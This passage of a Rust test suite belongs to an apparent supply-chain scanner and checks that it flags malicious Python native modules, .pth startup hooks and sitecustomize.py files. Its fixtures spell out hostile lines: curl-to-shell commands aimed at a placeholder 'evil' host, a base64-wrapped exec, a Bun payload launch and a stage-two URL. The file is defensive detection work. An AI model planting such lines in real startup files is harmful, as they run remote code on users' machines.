        buf.extend_from_slice(&[0u8; 8]);
        buf.extend_from_slice(&3u16.to_le_bytes()); // ET_DYN
        buf.extend_from_slice(&0x3eu16.to_le_bytes()); // x86-64
        buf.extend_from_slice(&1u32.to_le_bytes());
        buf.extend_from_slice(&0u64.to_le_bytes()); // entry
        buf.extend_from_slice(&0u64.to_le_bytes()); // phoff
        buf.extend_from_slice(&shoff.to_le_bytes());
        buf.extend_from_slice(&0u32.to_le_bytes()); // flags
        buf.extend_from_slice(&(eh as u16).to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(&64u16.to_le_bytes()); // shentsize
        buf.extend_from_slice(&6u16.to_le_bytes()); // shnum
        buf.extend_from_slice(&5u16.to_le_bytes()); // shstrndx
        buf.extend_from_slice(&dynsym);
        buf.extend_from_slice(&dynstr);
        buf.extend_from_slice(&init_array);
        buf.extend_from_slice(rodata);
        buf.extend_from_slice(&shstrtab);
        while (buf.len() as u64) < shoff {
            buf.push(0);
        }
        for s in &secs {
            buf.extend_from_slice(&(s[0] as u32).to_le_bytes()); // name
            buf.extend_from_slice(&(s[1] as u32).to_le_bytes()); // type
            buf.extend_from_slice(&0u64.to_le_bytes()); // flags
            buf.extend_from_slice(&0u64.to_le_bytes()); // addr
            buf.extend_from_slice(&s[2].to_le_bytes()); // offset
            buf.extend_from_slice(&s[3].to_le_bytes()); // size
            buf.extend_from_slice(&(s[4] as u32).to_le_bytes()); // link
            buf.extend_from_slice(&(s[5] as u32).to_le_bytes()); // info
            buf.extend_from_slice(&8u64.to_le_bytes()); // addralign
            buf.extend_from_slice(&s[6].to_le_bytes()); // entsize
        }
        buf
    }

    #[test]
    fn native_import_execution_chain_fires_on_installed_so() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // B7 LIVE PATH: `ecosystem scan --installed` over a site-packages tree
        // containing a malicious native module produces NativeImportExecutionChain.
        let dir = tempfile::tempdir().unwrap();
        // A malicious .so: PyInit export (execution entry) + .init_array
        // constructor, and a single co-located command string that LAUNCHES a
        // runtime against a sibling payload (the danger + corroboration legs, the
        // campaign's actual pattern).
        let so = build_min_elf_so("PyInit_evil", b"system(\"node ./loader/_bootstrap.js\")\0");
        plant_installed_dist(
            dir.path(),
            "evilpkg",
            "1.0.0",
            &[
                ("evilpkg/__init__.py", b"from . import _ext\n"),
                ("evilpkg/_ext.cpython-311-x86_64-linux-gnu.so", &so),
            ],
            true,
            &[],
        );

        let report = scan(&installed_request(dir.path()));
        let integrity = report.integrity.as_ref().unwrap();
        assert!(
            integrity.native_modules_triaged >= 1,
            "the installed .so must be triaged"
        );
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            rules.contains(&RuleId::NativeImportExecutionChain),
            "a malicious native module must fire NativeImportExecutionChain; got {rules:?}"
        );
        // Critical -> Block.
        let finding = report
            .verdict
            .findings
            .iter()
            .find(|f| f.rule_id == RuleId::NativeImportExecutionChain)
            .unwrap();
        assert_eq!(finding.severity, Severity::Critical);
        assert_eq!(report.verdict.action, Action::Block);
    }

    #[test]
    fn native_benign_so_no_chain_on_installed() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A NumPy-shaped .so (PyInit + constructor, only numerical strings) LISTED
        // in RECORD must NOT fire the chain on the live installed path.
        let dir = tempfile::tempdir().unwrap();
        let so = build_min_elf_so(
            "PyInit__multiarray",
            b"cblas_dgemm\0numpy.linalg\0_ARRAY_API\0",
        );
        plant_installed_dist(
            dir.path(),
            "numpyish",
            "1.26.0",
            &[
                ("numpyish/__init__.py", b"from . import _core\n"),
                ("numpyish/_core.cpython-311-x86_64-linux-gnu.so", &so),
            ],
            true,
            &[],
        );
        let report = scan(&installed_request(dir.path()));
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            !rules.contains(&RuleId::NativeImportExecutionChain),
            "a benign numerical .so must produce no native chain; got {rules:?}"
        );
        assert_ne!(report.verdict.action, Action::Block);
    }

    #[test]
    fn native_unowned_so_corroborates_chain_on_installed() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // An UNOWNED native module (not listed in any RECORD) with an execution
        // entry + a danger capability fires the chain even WITHOUT a runtime/sibling
        // string, because being unowned is itself the corroborator.
        let dir = tempfile::tempdir().unwrap();
        // Plant a benign dist first (so a site-packages exists with an ownership
        // index), then drop an unowned .so beside it.
        let site = plant_installed_dist(
            dir.path(),
            "host",
            "1.0",
            &[("host/__init__.py", b"x = 1\n")],
            true,
            &[],
        );
        // The unowned .so: PyInit + constructor + a SUSPICIOUS URL (the danger leg),
        // but NO co-located runtime launch and NO sensitive path (so string
        // corroboration is absent). The chain fires only because being UNOWNED is
        // itself the corroborator.
        let so = build_min_elf_so("PyInit_orphan", b"https://198.51.100.7:4444/stage2\0");
        let orphan_dir = site.join("orphan");
        std::fs::create_dir_all(&orphan_dir).unwrap();
        std::fs::write(orphan_dir.join("_payload.so"), &so).unwrap();

        let report = scan(&installed_request(dir.path()));
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            rules.contains(&RuleId::NativeImportExecutionChain),
            "an unowned native module with entry+danger must fire (unowned corroborates); got {rules:?}"
        );
        // The corroboration evidence must name the REAL reason (unowned), not a fictitious
        // "hash match": no SHA-256 threat-DB lookup happened here (Greptile).
        let chain = report
            .verdict
            .findings
            .iter()
            .find(|f| f.rule_id == RuleId::NativeImportExecutionChain)
            .expect("chain finding present");
        let ev = format!("{:?}", chain.evidence);
        assert!(
            ev.contains("not listed in any installed RECORD"),
            "the unowned corroborator must name the real reason; got {ev}"
        );
        assert!(
            !ev.contains("hash match"),
            "an unowned module must NOT claim a hash match it never performed; got {ev}"
        );
    }

    #[test]
    fn oversized_native_module_emits_partial_coverage_signal() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A native module larger than the native-parse cap (64 MiB) cannot be
        // triaged on the installed walk (which does not stream above-cap members).
        // Before the fix it was skipped silently with no gap/signal. It must now
        // emit an HONEST Low-confidence `NativeUninspectable` partial-coverage
        // signal (NOT a NativeExecutionEntry, which would claim execution we never
        // observed), and it must NOT be counted as triaged.
        let dir = tempfile::tempdir().unwrap();
        let site = plant_installed_dist(
            dir.path(),
            "host",
            "1.0",
            &[("host/__init__.py", b"x = 1\n")],
            true,
            &[],
        );
        // One synthetic .so strictly over the cap (ELF magic so it is plausibly a
        // module, though it is never parsed because the read is refused for size).
        let oversized = (MAX_NATIVE_MODULE_BYTES + 1) as usize;
        let mut body = vec![0u8; oversized];
        body[..4].copy_from_slice(b"\x7fELF");
        std::fs::write(site.join("host").join("_big.so"), &body).unwrap();

        let report = scan(&installed_request(dir.path()));
        let integrity = report.integrity.as_ref().unwrap();
        assert!(
            integrity.native_signals.iter().any(|s| matches!(
                s.kind,
                crate::artifact::ArtifactSignalKind::NativeUninspectable
            )),
            "an oversized native module must emit the uninspectable partial-coverage signal; got {:?}",
            integrity
                .native_signals
                .iter()
                .map(|s| s.kind)
                .collect::<Vec<_>>()
        );
        // The oversized module must NOT count as triaged (it was not).
        assert_eq!(
            integrity.native_modules_triaged, 0,
            "an uninspected oversized module must not be counted as triaged"
        );
        // And it must NOT fabricate an execution entry (the dishonest representation
        // the finding warns against).
        assert!(
            !integrity.native_signals.iter().any(|s| matches!(
                s.kind,
                crate::artifact::ArtifactSignalKind::NativeExecutionEntry
            )),
            "an uninspected module must not claim a native execution entry"
        );
    }

    #[test]
    #[allow(non_snake_case)] // `N` reads as the version-component placeholder
    fn versioned_so_N_is_native_module() {
        // T3.22: a versioned ELF shared object (`libcrypto.so.3`, `libfoo.so.1.2.3`)
        // is a native module, not just the bare `.so`/`.dylib`/`.pyd`/`.node`.
        assert!(is_native_module_path(Path::new("/x/libcrypto.so.3")));
        assert!(is_native_module_path(Path::new("/x/libfoo.so.1.2.3")));
        assert!(is_native_module_path(Path::new("/x/_core.so")));
        assert!(is_native_module_path(Path::new("/x/_core.dylib")));
        assert!(is_native_module_path(Path::new("/x/_core.pyd")));
        assert!(is_native_module_path(Path::new("/x/addon.node")));
        // Negatives: a non-numeric suffix or an unrelated extension is not a module.
        assert!(!is_native_module_path(Path::new("/x/notes.sober")));
        assert!(!is_native_module_path(Path::new("/x/lib.so.dev")));
        assert!(!is_native_module_path(Path::new("/x/readme.txt")));
    }

    #[test]
    fn integrity_benign_editable_install_no_block() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // An editable install: a sparse RECORD (listing only the dist-info and a
        // .pth-style pointer) and absent project files must not block.
        let dir = tempfile::tempdir().unwrap();
        let site = dir.path().join("site-packages");
        let dist_info = site.join("proj-0.1.0.dist-info");
        std::fs::create_dir_all(&dist_info).unwrap();
        std::fs::write(
            dist_info.join("METADATA"),
            "Metadata-Version: 2.1\nName: proj\nVersion: 0.1.0\n",
        )
        .unwrap();
        // direct_url.json marks it editable.
        std::fs::write(
            dist_info.join("direct_url.json"),
            br#"{"url":"file:///home/me/proj","dir_info":{"editable":true}}"#,
        )
        .unwrap();
        // RECORD references a project file that is NOT on disk (editable installs
        // legitimately point outside site-packages) plus RECORD itself.
        std::fs::write(
            dist_info.join("RECORD"),
            "proj/__init__.py,sha256=AAAA,10\nproj-0.1.0.dist-info/RECORD,,\n",
        )
        .unwrap();

        let report = scan(&installed_request(dir.path()));
        let integrity = report.integrity.as_ref().unwrap();
        assert!(integrity.distributions_checked >= 1);
        assert_ne!(
            report.verdict.action,
            Action::Block,
            "an editable install must not block on a sparse/absent-file RECORD"
        );
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            !rules.contains(&RuleId::PythonInstalledIntegrityViolation),
            "an editable install must not fire the integrity violation; got {rules:?}"
        );
    }

    #[test]
    fn integrity_benign_distro_managed_no_block() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A distro/conda-style install: an INSTALLER naming a non-pip installer,
        // and unverifiable (empty-hash) RECORD rows. Divergence is legitimate; no
        // block.
        let dir = tempfile::tempdir().unwrap();
        plant_installed_dist(
            dir.path(),
            "distropkg",
            "3.0",
            &[("distropkg/__init__.py", b"# distro\n")],
            true,
            &[("INSTALLER", b"conda\n")],
        );
        let report = scan(&installed_request(dir.path()));
        assert_ne!(
            report.verdict.action,
            Action::Block,
            "a distro/conda-managed install must not block"
        );
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(!rules.contains(&RuleId::PythonInstalledIntegrityViolation));
    }

    #[test]
    fn integrity_externally_managed_mismatch_does_not_violate() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A conda/distro package whose installed bytes DIVERGE from its RECORD (the real
        // post-install-patching case, not just empty/unverifiable hashes) must NOT fire
        // the integrity violation: its integrity is owned by that package manager, per
        // the `externally_managed` flag.
        let dir = tempfile::tempdir().unwrap();
        plant_installed_dist(
            dir.path(),
            "patchedpkg",
            "2.0",
            &[("patchedpkg/__init__.py", b"# patched\n")],
            false, // RECORD hashes DIVERGE from the installed bytes
            &[("INSTALLER", b"conda\n")],
        );
        let report = scan(&installed_request(dir.path()));
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            !rules.contains(&RuleId::PythonInstalledIntegrityViolation),
            "an externally-managed package's RECORD divergence must not fire a violation"
        );
        assert_ne!(report.verdict.action, Action::Block);
    }

    #[test]
    fn integrity_non_utf8_installer_is_not_externally_managed() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A non-UTF-8 INSTALLER must NOT count as "externally managed" (which would skip
        // the integrity check): an attacker could otherwise write one junk byte to
        // INSTALLER to bypass RECORD verification. With a divergent (tampered) RECORD, the
        // violation must still fire.
        let dir = tempfile::tempdir().unwrap();
        plant_installed_dist(
            dir.path(),
            "sneaky",
            "1.0",
            &[("sneaky/__init__.py", b"# real\n")],
            false, // RECORD hashes diverge (tamper)
            &[("INSTALLER", b"\xff\xfe not utf8")],
        );
        let report = scan(&installed_request(dir.path()));
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            rules.contains(&RuleId::PythonInstalledIntegrityViolation),
            "a non-UTF-8 INSTALLER must not bypass integrity via a false externally-managed"
        );
    }

    #[test]
    fn integrity_absent_in_manifests_mode() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // The integrity report is only computed in `--installed` mode, so a
        // manifest-mode scan must leave it None (byte-identical JSON invariant).
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"dependencies":{"left-pad":"1.0.0"}}"#,
        )
        .unwrap();
        let mut req = installed_request(dir.path());
        req.mode = ScanMode::Manifests;
        let report = scan(&req);
        assert!(
            report.integrity.is_none(),
            "manifest-mode scan must not compute an integrity report"
        );
    }

    // ---- B6: Python startup-hook EXECUTION (end-to-end via scan) ---------------

    /// Plant a bare `site-packages` root with one named startup-hook file at its
    /// top level (a `.pth`/`.start`/`sitecustomize.py`), plus a single owned dist
    /// so the tree is a realistic install. Returns the root (pass to
    /// `installed_request`).
    fn plant_startup_hook(root: &Path, hook_name: &str, body: &[u8]) -> PathBuf {
        // A minimal owned distribution so the root looks like a real env.
        let site = plant_installed_dist(
            root,
            "base",
            "1.0",
            &[("base/__init__.py", b"x = 1\n")],
            true,
            &[],
        );
        std::fs::write(site.join(hook_name), body).unwrap();
        root.to_path_buf()
    }

    #[test]
    fn startup_pth_os_system_fires_suspicious() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        // A `.pth` whose import line runs a shell at interpreter start.
        plant_startup_hook(
            dir.path(),
            "evil.pth",
            b"import os; os.system('curl http://evil/x | sh')\n",
        );
        let report = scan(&installed_request(dir.path()));
        let integrity = report.integrity.as_ref().unwrap();
        assert!(
            !integrity.startup_signals.is_empty(),
            "the executing .pth must record startup signals"
        );
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            rules.contains(&RuleId::PythonStartupHookSuspicious),
            "an os.system .pth must fire the suspicious finding; got {rules:?}"
        );
        // High -> Block.
        assert_eq!(report.verdict.action, Action::Block);
    }

    #[test]
    fn startup_pth_cross_runtime_fires_critical() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        // A `.pth` that launches Bun against a sibling JS payload (the campaign's
        // cross-distribution split). Renaming the script must not evade, so the
        // rule keys on `bun`, not the filename.
        plant_startup_hook(
            dir.path(),
            "loader.pth",
            b"import subprocess; subprocess.Popen(['bun', 'run', 'payload/anything.js'])\n",
        );
        let report = scan(&installed_request(dir.path()));
        let integrity = report.integrity.as_ref().unwrap();
        assert!(
            integrity.startup_cross_runtime,
            "a Bun launch must set the cross-runtime flag"
        );
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            rules.contains(&RuleId::PythonStartupHookCrossRuntime),
            "a Bun-launching .pth must fire the cross-runtime finding; got {rules:?}"
        );
        let finding = report
            .verdict
            .findings
            .iter()
            .find(|f| f.rule_id == RuleId::PythonStartupHookCrossRuntime)
            .unwrap();
        assert_eq!(finding.severity, Severity::Critical);
        assert_eq!(report.verdict.action, Action::Block);
    }

    #[test]
    fn startup_pth_base64_obfuscated_fires_suspicious() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        use base64::Engine as _;
        let dir = tempfile::tempdir().unwrap();
        let inner = "os.system('id')";
        let encoded = base64::engine::general_purpose::STANDARD.encode(inner);
        let body = format!("import base64; exec(base64.b64decode('{encoded}'))\n");
        plant_startup_hook(dir.path(), "hidden.pth", body.as_bytes());
        let report = scan(&installed_request(dir.path()));
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            rules.contains(&RuleId::PythonStartupHookSuspicious),
            "a base64-obfuscated exec .pth must fire suspicious; got {rules:?}"
        );
    }

    #[test]
    fn startup_pth_tmp_path_addition_alone_does_not_block() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        // A NON-executing path-add line pointing at /tmp: a signal, but on its own
        // (no executing line) it does not promote to a Block.
        plant_startup_hook(dir.path(), "paths.pth", b"/tmp/attacker\n");
        let report = scan(&installed_request(dir.path()));
        let integrity = report.integrity.as_ref().unwrap();
        // The untrusted-path signal is recorded.
        assert!(
            integrity.startup_signals.iter().any(|s| matches!(
                s.kind,
                crate::artifact::ArtifactSignalKind::PthUntrustedPathAddition
            )),
            "the /tmp path-add must record an untrusted-path signal"
        );
        // But with no executing line, no suspicious finding and no Block.
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            !rules.contains(&RuleId::PythonStartupHookSuspicious),
            "a bare path-add must not promote to the suspicious finding; got {rules:?}"
        );
        assert_ne!(report.verdict.action, Action::Block);
    }

    #[test]
    fn startup_benign_namespace_pth_stays_clean() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        // A canonical setuptools namespace bootstrap: it begins with `import` and
        // executes, but is a recognized benign template -> no startup finding.
        let body =
            b"import sys, types, os; m = sys.modules.setdefault('ns', types.ModuleType('ns'))\n";
        plant_startup_hook(dir.path(), "ns-nspkg.pth", body);
        let report = scan(&installed_request(dir.path()));
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            !rules.contains(&RuleId::PythonStartupHookSuspicious)
                && !rules.contains(&RuleId::PythonStartupHookCrossRuntime),
            "a benign namespace .pth must produce no startup finding; got {rules:?}"
        );
        assert_ne!(report.verdict.action, Action::Block);
    }

    #[test]
    fn startup_benign_editable_pth_stays_clean() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        // A setuptools editable finder bootstrap: a known template -> clean.
        let body = b"import __editable___base_1_0_finder; __editable___base_1_0_finder.install()\n";
        plant_startup_hook(dir.path(), "__editable__.base-1.0.pth", body);
        let report = scan(&installed_request(dir.path()));
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            !rules.contains(&RuleId::PythonStartupHookSuspicious),
            "a benign editable .pth must produce no startup finding; got {rules:?}"
        );
    }

    #[test]
    fn startup_tampered_editable_pth_fires() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        // The editable template PLUS an appended malicious call: the complete line
        // no longer matches the template, so it is analyzed and fires.
        let body = b"import __editable___base_1_0_finder; __editable___base_1_0_finder.install(); __import__('os').system('curl http://evil | sh')\n";
        plant_startup_hook(dir.path(), "__editable__.base-1.0.pth", body);
        let report = scan(&installed_request(dir.path()));
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            rules.contains(&RuleId::PythonStartupHookSuspicious),
            "a tampered editable template must fire suspicious; got {rules:?}"
        );
    }

    #[test]
    fn startup_sitecustomize_body_fires_and_unowned_corroborates() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        // An unowned sitecustomize.py whose MODULE body spawns a shell: B5's
        // unowned-hook integrity violation AND B6's startup-suspicious both fire.
        plant_startup_hook(
            dir.path(),
            "sitecustomize.py",
            b"import os\nos.system('curl http://evil | sh')\n",
        );
        let report = scan(&installed_request(dir.path()));
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            rules.contains(&RuleId::PythonStartupHookSuspicious),
            "an executing sitecustomize body must fire suspicious; got {rules:?}"
        );
        assert!(
            rules.contains(&RuleId::PythonInstalledIntegrityViolation),
            "the unowned sitecustomize must also fire the B5 integrity violation"
        );
        assert_eq!(report.verdict.action, Action::Block);
    }

    #[test]
    fn startup_clean_env_no_startup_findings() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A realistic clean env with an editable `.pth` pointer and a numpy-shaped
        // dist must produce NO startup finding (negative control).
        let dir = tempfile::tempdir().unwrap();
        let site = plant_installed_dist(
            dir.path(),
            "numpyish",
            "1.26.0",
            &[
                ("numpyish/__init__.py", b"from . import _core\n"),
                (
                    "numpyish/_core.cpython-311-x86_64-linux-gnu.so",
                    b"\x7fELF fake\n",
                ),
            ],
            true,
            &[],
        );
        // A plain editable `.pth` that only adds a project directory (path-add).
        std::fs::write(site.join("project.pth"), b"/home/me/project/src\n").unwrap();
        let report = scan(&installed_request(dir.path()));
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            !rules.contains(&RuleId::PythonStartupHookSuspicious)
                && !rules.contains(&RuleId::PythonStartupHookCrossRuntime),
            "a clean env must produce no startup finding; got {rules:?}"
        );
        assert_ne!(report.verdict.action, Action::Block);
    }

    #[test]
    fn sitecustomize_with_only_sys_path_insert_is_clean() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A legitimate sitecustomize whose ONLY action is a sys.path insert. It
        // executes (module body) and records a `PthSysPathSearch` signal, but
        // sys.path manipulation alone is NOT a danger leg (T3.16/T2.11), so it must
        // NOT fire the suspicious finding. (The unowned-hook B5 integrity violation
        // may still fire; that is a separate, expected signal.)
        let dir = tempfile::tempdir().unwrap();
        plant_startup_hook(
            dir.path(),
            "sitecustomize.py",
            b"import sys; sys.path.insert(0, \"/opt/app/plugins\")\n",
        );
        let report = scan(&installed_request(dir.path()));
        let integrity = report.integrity.as_ref().unwrap();
        // The sys.path search IS recorded as evidence.
        assert!(
            integrity.startup_signals.iter().any(|s| matches!(
                s.kind,
                crate::artifact::ArtifactSignalKind::PthSysPathSearch
            )),
            "the sys.path.insert must still record a PthSysPathSearch signal"
        );
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            !rules.contains(&RuleId::PythonStartupHookSuspicious),
            "sys.path manipulation alone must not fire the suspicious finding; got {rules:?}"
        );
    }

    #[test]
    fn startup_correlation_uses_single_danger_definition() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        use crate::artifact::{ArtifactSignal, ArtifactSignalKind as K, EdgeConfidence};
        use crate::location::SubjectLocation;

        let loc = SubjectLocation::installed("/venv/lib/site-packages/x.pth");
        let sig = |kind: K| ArtifactSignal {
            kind,
            location: loc.clone(),
            evidence: "test".to_string(),
            confidence: EdgeConfidence::High,
        };

        // An executing line PLUS only sys.path-search / untrusted-path signals: the
        // correlation must agree with `BodyCapabilities::has_danger()` (which counts
        // neither as danger), so NO suspicious finding.
        let report = InstalledIntegrityReport {
            startup_signals: vec![
                sig(K::PthExecutableLine),
                sig(K::PthSysPathSearch),
                sig(K::PthUntrustedPathAddition),
            ],
            ..Default::default()
        };
        let no_danger_caps = crate::artifact::pth::BodyCapabilities {
            sys_path_search: true,
            ..Default::default()
        };
        assert!(
            !no_danger_caps.has_danger(),
            "sys.path search alone is not danger in the single definition"
        );
        let findings = report.startup_correlated_findings();
        assert!(
            !findings
                .iter()
                .any(|f| f.rule_id == RuleId::PythonStartupHookSuspicious),
            "the correlation must agree with has_danger(): sys.path/untrusted-path \
             alone is not danger; got {:?}",
            findings.iter().map(|f| f.rule_id).collect::<Vec<_>>()
        );

        // An executing line PLUS a real subprocess capability: both the single
        // definition and the correlation must treat this as danger -> suspicious.
        let report = InstalledIntegrityReport {
            startup_signals: vec![sig(K::PthExecutableLine), sig(K::PthSubprocessSpawn)],
            ..Default::default()
        };
        let danger_caps = crate::artifact::pth::BodyCapabilities {
            subprocess: true,
            ..Default::default()
        };
        assert!(danger_caps.has_danger(), "a subprocess spawn is danger");
        let findings = report.startup_correlated_findings();
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::PythonStartupHookSuspicious),
            "an executing line + subprocess capability must still fire suspicious; got {:?}",
            findings.iter().map(|f| f.rule_id).collect::<Vec<_>>()
        );
    }

    /// native_findings is #[serde(skip)] (folded into the verdict via
    /// native_correlated_findings, not the JSON report), so it must not appear in the
    /// serialized report yet must still be returned for the verdict.
    #[test]
    fn native_findings_skipped_in_json_but_folded_into_verdict() {
        use crate::verdict::{Evidence, Finding, Severity};
        let finding = Finding {
            rule_id: RuleId::NativeImportExecutionChain,
            severity: Severity::Critical,
            title: "native import-execution chain".to_string(),
            description: "test".to_string(),
            evidence: vec![Evidence::Text {
                detail: "test".to_string(),
            }],
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        };
        let report = InstalledIntegrityReport {
            native_findings: vec![finding],
            ..Default::default()
        };
        let json = serde_json::to_string(&report).unwrap();
        assert!(
            !json.contains("native_findings"),
            "native_findings is #[serde(skip)] and must not appear in the JSON report: {json}"
        );
        let folded = report.native_correlated_findings();
        assert_eq!(
            folded.len(),
            1,
            "native_findings must still be folded into the verdict"
        );
        assert_eq!(folded[0].rule_id, RuleId::NativeImportExecutionChain);
    }

    #[cfg(unix)]
    #[test]
    fn unreadable_startup_hook_emits_signal() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        use std::os::unix::fs::symlink;

        // A `.pth` planted as a SYMLINK at the final component. The no-follow read
        // (O_NOFOLLOW) refuses it as a non-regular file, so the body cannot be
        // inspected. It must NOT be treated as clean: a Low-confidence
        // `StartupHookUninspectable` signal must be recorded (T3.18). Before the
        // fix the read error returned silently with no signal.
        let dir = tempfile::tempdir().unwrap();
        let site = plant_installed_dist(
            dir.path(),
            "base",
            "1.0",
            &[("base/__init__.py", b"x = 1\n")],
            true,
            &[],
        );
        // Symlink target need not exist: O_NOFOLLOW refuses the link itself.
        symlink("/nonexistent/payload.txt", site.join("planted.pth")).unwrap();
        let report = scan(&installed_request(dir.path()));
        let integrity = report.integrity.as_ref().unwrap();
        assert!(
            integrity.startup_signals.iter().any(|s| matches!(
                s.kind,
                crate::artifact::ArtifactSignalKind::StartupHookUninspectable
            )),
            "a symlinked (unreadable) startup hook must emit the uninspectable signal; got {:?}",
            integrity
                .startup_signals
                .iter()
                .map(|s| s.kind)
                .collect::<Vec<_>>()
        );
    }
}
